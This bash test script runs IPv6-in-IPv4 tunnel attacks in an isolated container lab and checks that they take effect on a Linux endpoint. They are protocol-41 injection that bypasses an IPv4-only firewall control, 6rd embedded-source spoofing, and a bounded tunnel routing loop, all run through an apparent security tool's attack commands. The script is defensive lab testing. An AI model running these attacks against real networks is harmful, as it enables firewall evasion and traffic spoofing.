#!/usr/bin/env bash
# ptjanus6 TUNNELS IMPACT tests (survey 7 - IPv6-in-IPv4 protocol-41 tunnels on plain Linux).
#
# For each tunnels module: snapshot the live endpoint/victim kernel state, fire the attack
# from the attacker node, re-snapshot, and assert the documented success signal actually
# happened on a REAL kernel `sit` datapath (IPv6-in-IPv4, IP protocol 41, via iproute2 -
# no Jool/tayga, no kernel module beyond the stock `sit` driver). This proves effect on a
# live tunnel endpoint, not just that the packet is well-formed (that is the pytest layer).
#
# Usage (after `sudo clab deploy -t tunnels.clab.yml`):  sudo bash impact.sh
# Runtime ~30-40 s.
set -uo pipefail

LAB=ptjanus6-tunnels
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

# Addressing (mirrors tunnels.clab.yml)
ENDP_6IN4=198.51.100.1        # endpoint 6in4 local (point-to-point sit to the attacker)
ENDP_6RD=198.51.100.2         # endpoint 6rd BR local
ENDP_LP=198.51.100.3          # endpoint loop-router R1 local
RELAY_LP=198.51.100.4         # relay loop-router R2 local
ATK_V4=198.51.100.66          # attacker IPv4 (the 6in4 tunnel's remote)
VICTIM6=2001:db8:7e::100      # IPv6-only victim, reachable only via the endpoint inner side
NAT_SRC=2001:db8:66::66       # attacker native IPv6 (the control path the firewall drops)
SIXRD_PFX=2001:6d::/32        # the endpoint's configured 6rd delegated prefix
HOPLIMIT=4                    # loop seed budget (bounded, non-amplifying - see note)

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }

# Bounded tcpdump capture on a node ($1 node $2 bpf $3 outfile $4 seconds). -U flushes each
# packet so a short-lived capture is readable the instant the attack fires.
cap_start(){ local n=$1 bpf=$2 out=$3 secs=$4
             onsh "$n" "rm -f $out"; onbg "$n" sh -c "timeout $secs tcpdump -lnU -i eth1 '$bpf' > $out 2>&1"; }
# count ICMPv6 echo-requests captured at a victim/relay
echoreqs(){ onsh "$1" "grep -c 'echo request' $2 2>/dev/null | head -1"; }
# sit6rd rx_errors counter (RFC 5969 9.2 spoof drops land here)
rd_rxerr(){ onsh endpoint "cat /sys/class/net/sit6rd/statistics/rx_errors 2>/dev/null | head -1"; }
# packet count on the FORWARD rule whose -i is eth1 (the IPv4-only-inspection DROP)
fw_eth1_drop(){ onsh endpoint "ip6tables -vn -L FORWARD | awk '/DROP/&&/eth1/{print \$1;exit}'"; }
# packet count on the FORWARD rule whose -i is the 6in4 tunnel (decapsulated path)
fw_tun_accept(){ onsh endpoint "ip6tables -vn -L FORWARD | awk '/ACCEPT/&&/sit6in4/{print \$1;exit}'"; }

echo "== facts =="
EMAC=$(on endpoint cat /sys/class/net/eth1/address | tr -d '\r')
echo "  endpoint eth1 MAC ${EMAC}  (attacker passes --dst-mac to avoid an ARP race, like dslite's --aftr-mac)"
echo "  endpoint sit tunnels:"; on endpoint ip -o tunnel show | grep -E 'sit6in4|sit6rd|tun_lp' | sed 's/^/    /'
echo "  relay    sit tunnels:"; on relay    ip -o tunnel show | grep -E 'tun_lp' | sed 's/^/    /'
# Deterministic start: clear any firewall state from a previous run.
on endpoint ip6tables -F 2>/dev/null
on relay    ip6tables -F 2>/dev/null

# =================================================================== 1. proto41-inject (7.1)
# Headline (RFC 6169 2.1 / RFC 7123): a device doing "IPv4-only inspection" controls what it
# can see natively but treats IP protocol 41 as opaque IPv4. We model that control as an
# ip6tables rule on the endpoint that DROPS *native* IPv6 crossing the inspected (eth1)
# interface. Native IPv6 is blocked; the SAME inner packet smuggled inside protocol 41 is
# decapsulated (its ingress is reclassified to the tunnel device, which the eth1-scoped
# control never sees) and ARRIVES at the victim - the bypass.
echo "== tunnels proto41-inject (7.1): native-IPv6 control DROPPED, proto-41 tunnel BYPASSES it =="

# (0) baseline: with NO firewall, native IPv6 attacker->victim is forwarded (path is live).
cap_start victim6 "icmp6 and ip6[40]==128" /tmp/p41_base.cap 6
sleep 1
on attacker ping6 -c2 -W2 "$VICTIM6" >/dev/null 2>&1
sleep 1
BASE=$(echoreqs victim6 /tmp/p41_base.cap)
echo "  baseline (no firewall): victim saw ${BASE} native echo-req(s)"
if [ "${BASE:-0}" -ge 1 ]; then
  ok "native IPv6 datapath live: attacker->victim is forwarded by the endpoint"
else no "native baseline did NOT reach the victim - fix the lab before trusting deltas"; fi

# (1a) install the IPv4-only-inspection firewall: DROP native IPv6 fwd in on eth1; a counting
#      ACCEPT on the 6in4 tunnel device shows the decapsulated path is a DIFFERENT ingress.
onsh endpoint "ip6tables -F FORWARD; ip6tables -A FORWARD -i sit6in4 -j ACCEPT; ip6tables -A FORWARD -i eth1 -j DROP; ip6tables -Z FORWARD"
cap_start victim6 "icmp6 and ip6[40]==128" /tmp/p41_ctl.cap 6
sleep 1
on attacker ping6 -c2 -W2 "$VICTIM6" >/dev/null 2>&1
sleep 1
CTL=$(echoreqs victim6 /tmp/p41_ctl.cap); CTL_DROP=$(fw_eth1_drop)
echo "  firewall ON: native echo-reqs at victim=${CTL:-0} (expect 0); eth1-DROP counter=${CTL_DROP:-0}"
if [ "${CTL:-1}" -eq 0 ] && [ "${CTL_DROP:-0}" -ge 1 ]; then
  ok "native IPv6 control path is BLOCKED (victim sees nothing; the eth1-scoped DROP fires)"
else no "native control not cleanly blocked (victim=${CTL}, drop=${CTL_DROP})"; fi

# (1b) the attack: wrap the SAME inner ICMPv6 Echo Request in IPv4 protocol 41 to the endpoint.
onsh endpoint "ip6tables -Z FORWARD"
cap_start victim6 "icmp6 and ip6[40]==128" /tmp/p41_tun.cap 6
sleep 1
on attacker $PT tunnels proto41-inject -i eth1 --attack --i-am-authorized \
   --target "$ENDP_6IN4" --outer-src "$ATK_V4" --outer-dst "$ENDP_6IN4" \
   --inner-src 2001:db8:dead::1 --inner-dst "$VICTIM6" --dst-mac "$EMAC" -c 1 >/tmp/p41.log 2>&1
grep -iE 'attack:' /tmp/p41.log | sed 's/^/    /'
sleep 2
TUN=$(echoreqs victim6 /tmp/p41_tun.cap); TUN_DROP=$(fw_eth1_drop); TUN_ACC=$(fw_tun_accept)
echo "  attack: smuggled echo-reqs at victim=${TUN:-0} (expect >=1); eth1-DROP=${TUN_DROP:-0} (expect 0); sit6in4-ACCEPT=${TUN_ACC:-0}"
onsh victim6 "grep 'echo request' /tmp/p41_tun.cap | head -1 | sed 's/^/    victim: /'"
if [ "${TUN:-0}" -ge 1 ] && [ "${TUN_DROP:-1}" -eq 0 ]; then
  ok "proto-41 BYPASS: inner IPv6 decapsulated + delivered to the victim while the IPv4-only control is blind to it"
else no "smuggled packet did not arrive clean (victim=${TUN}, eth1-DROP=${TUN_DROP})"; fi
onsh endpoint "ip6tables -F FORWARD"   # restore for the next test

# ====================================================================== 2. 6rd-spoof (7.3)
# RFC 5969 9.2: a 6rd endpoint MUST drop a packet whose inner 6rd source embeds an IPv4 that
# differs from the outer IPv4 source. We first prove the 6rd decap path works with a MATCHING
# packet, then send the MISMATCH and MEASURE whether Linux enforces the check (do not assume).
echo "== tunnels 6rd-spoof (7.3, RFC 5969 9.2): embedded-source != outer-source =="

# (2a) matching control: embed the attacker's OWN v4 (== outer src) -> must decap + forward.
B=$(rd_rxerr)
cap_start victim6 "icmp6 and ip6[40]==128" /tmp/rd_match.cap 6
sleep 1
on attacker $PT tunnels 6rd-spoof -i eth1 --attack --i-am-authorized \
   --target "$ENDP_6RD" --outer-src "$ATK_V4" --outer-dst "$ENDP_6RD" \
   --sixrd-prefix "$SIXRD_PFX" --spoof-v4 "$ATK_V4" --inner-dst "$VICTIM6" --dst-mac "$EMAC" -c 1 >/dev/null 2>&1
sleep 2
MATCH=$(echoreqs victim6 /tmp/rd_match.cap); A=$(rd_rxerr)
echo "  MATCHING (embed ${ATK_V4} == outer ${ATK_V4}): victim saw=${MATCH:-0} (expect >=1); sit6rd rx_errors ${B:-0}->${A:-0}"
onsh victim6 "grep 'echo request' /tmp/rd_match.cap | head -1 | sed 's/^/    victim: /'"
if [ "${MATCH:-0}" -ge 1 ]; then
  ok "6rd decap path live: a well-formed (matching-source) 6rd packet is decapsulated + forwarded to the victim"
else no "matching 6rd packet did NOT reach the victim - 6rd path broken, mismatch test would be meaningless"; fi

# (2b) the attack: embed a DIFFERENT v4 (!= outer src) -> the RFC 5969 9.2 MUST-drop condition.
B=$(rd_rxerr)
cap_start victim6 "icmp6 and ip6[40]==128" /tmp/rd_mis.cap 6
sleep 1
on attacker $PT tunnels 6rd-spoof -i eth1 --attack --i-am-authorized \
   --target "$ENDP_6RD" --outer-src "$ATK_V4" --outer-dst "$ENDP_6RD" \
   --sixrd-prefix "$SIXRD_PFX" --spoof-v4 198.51.100.7 --inner-dst "$VICTIM6" --dst-mac "$EMAC" -c 1 >/tmp/rd.log 2>&1
grep -iE 'attack:' /tmp/rd.log | sed 's/^/    /'
sleep 2
MIS=$(echoreqs victim6 /tmp/rd_mis.cap); A=$(rd_rxerr)
echo "  MISMATCH (embed 198.51.100.7 != outer ${ATK_V4}): victim saw=${MIS:-0}; sit6rd rx_errors ${B:-0}->${A:-0}"
if [ "${MIS:-1}" -eq 0 ] && [ "${A:-0}" -gt "${B:-0}" ]; then
  ok "RFC 5969 9.2 ENFORCED: Linux 6rd DROPS the embedded-source mismatch and counts it (rx_errors ${B}->${A}, victim saw nothing)"
elif [ "${MIS:-0}" -ge 1 ]; then
  no "RFC 5969 9.2 NOT enforced (FINDING): the mismatched 6rd packet was decapsulated + forwarded to the victim"
else
  no "6rd mismatch: inconclusive (victim=${MIS}, rx_errors ${B}->${A}) - inspect manually"; fi

# ================================================================= 3. tunnel-loop (7.2, RFC 6324)
# A LIVE amplification loop is destructive, so we do NOT stage a self-sustaining one. Instead we
# inject exactly ONE seed with a LOW inner Hop Limit and watch a BOUNDED bounce between two real
# tunnel routers (endpoint=R1 <-> relay=R2), the inner Hop Limit decrementing each pass until it
# hits the floor and the packet STOPS - the mechanism, with no self-sustaining DoS (single seed,
# no multiplication, guaranteed to terminate in <= HOPLIMIT passes). See labs/README.md for the
# fidelity caveat (hand-built mutual 2002::/16 routing loop; the embedded-IPv4 auto-derivation
# that selects the next hop is validated at Layer 1 by tests/test_tunnels_plugins.py).
echo "== tunnels tunnel-loop (7.2, RFC 6324): BOUNDED seed bounce (hoplimit=${HOPLIMIT}), NOT a live amplification loop =="
# Same-interface forwarding on a p2p tunnel makes the kernel emit ICMPv6 Redirects (and a
# Time-Exceeded at the floor) whose dst is in 2002::/16 and would themselves loop; drop those at
# the source so the capture shows ONLY the seed. This is lab hygiene, not part of the attack.
for n in endpoint relay; do
  onsh "$n" "ip6tables -F OUTPUT; ip6tables -A OUTPUT -p ipv6-icmp --icmpv6-type redirect -j DROP; ip6tables -A OUTPUT -p ipv6-icmp --icmpv6-type time-exceeded -j DROP"
done
on endpoint ping -c1 -W1 "$RELAY_LP" >/dev/null 2>&1   # prime ARP .3<->.4 (no first-pass race)
# Verbose capture (-v): we need the DECODED inner IPv6 Hop Limit to show the decrement.
onsh relay "rm -f /tmp/loop.cap"; onbg relay sh -c "timeout 6 tcpdump -lnvU -i eth1 'ip proto 41' > /tmp/loop.cap 2>&1"
sleep 1
on attacker $PT tunnels tunnel-loop -i eth1 --attack --i-am-authorized \
   --target "$ENDP_LP" --outer-src "$ATK_V4" --outer-dst "$ENDP_LP" \
   --r1-v4 "$ENDP_LP" --r2-v4 "$RELAY_LP" --hoplimit "$HOPLIMIT" --dst-mac "$EMAC" -c 1 >/tmp/loop.log 2>&1
grep -iE 'attack:' /tmp/loop.log | sed 's/^/    /'
sleep 2.5
CENSUS=$(onsh relay "grep -oE 'ICMP6, [a-z ]+' /tmp/loop.cap | sort | uniq -c | tr '\n' ';'")
NPASS=$(echoreqs relay /tmp/loop.cap)
TOTAL=$(onsh relay "grep -c 'ICMP6' /tmp/loop.cap | head -1")
HFIRST=$(onsh relay "grep 'echo request' /tmp/loop.cap | grep -oE 'hlim [0-9]+' | head -1 | grep -oE '[0-9]+'")
HLAST=$(onsh relay  "grep 'echo request' /tmp/loop.cap | grep -oE 'hlim [0-9]+' | tail -1 | grep -oE '[0-9]+'")
echo "  capture census: ${CENSUS}"
echo "  seed bounce on the R1<->R2 link (each row = one tunnelled pass):"
onsh relay "grep 'echo request' /tmp/loop.cap | grep -oE '198.51.100.[34] > 198.51.100.[34]: IP6 \(hlim [0-9]+' | sed -E 's/: IP6 \(/  /; s/^/    /'"
echo "  echo-request passes=${NPASS:-0}  first-hlim=${HFIRST:-?}  last-hlim=${HLAST:-?}  total-ICMP6-frames=${TOTAL:-0}"
if [ "${NPASS:-0}" -ge 2 ] && [ "${NPASS:-0}" -le "$HOPLIMIT" ] \
   && [ "${HFIRST:-0}" -lt "$HOPLIMIT" ] && [ "${HLAST:-99}" -lt "${HFIRST:-0}" ] \
   && [ "${TOTAL:-999}" -le $(( HOPLIMIT + 1 )) ]; then
  ok "BOUNDED RFC 6324 bounce: seed crossed the R1<->R2 link ${NPASS}x, inner Hop Limit ${HFIRST}->${HLAST} then STOPPED (no amplification, terminated within the ${HOPLIMIT}-pass budget)"
else
  no "loop bounce not cleanly bounded/decrementing (passes=${NPASS}, hlim ${HFIRST}->${HLAST}, total=${TOTAL})"; fi

echo ""
echo "==================== TUNNELS IMPACT RESULTS: ${PASS} passed, ${FAIL} failed ===================="
exit $(( FAIL > 0 ? 1 : 0 ))
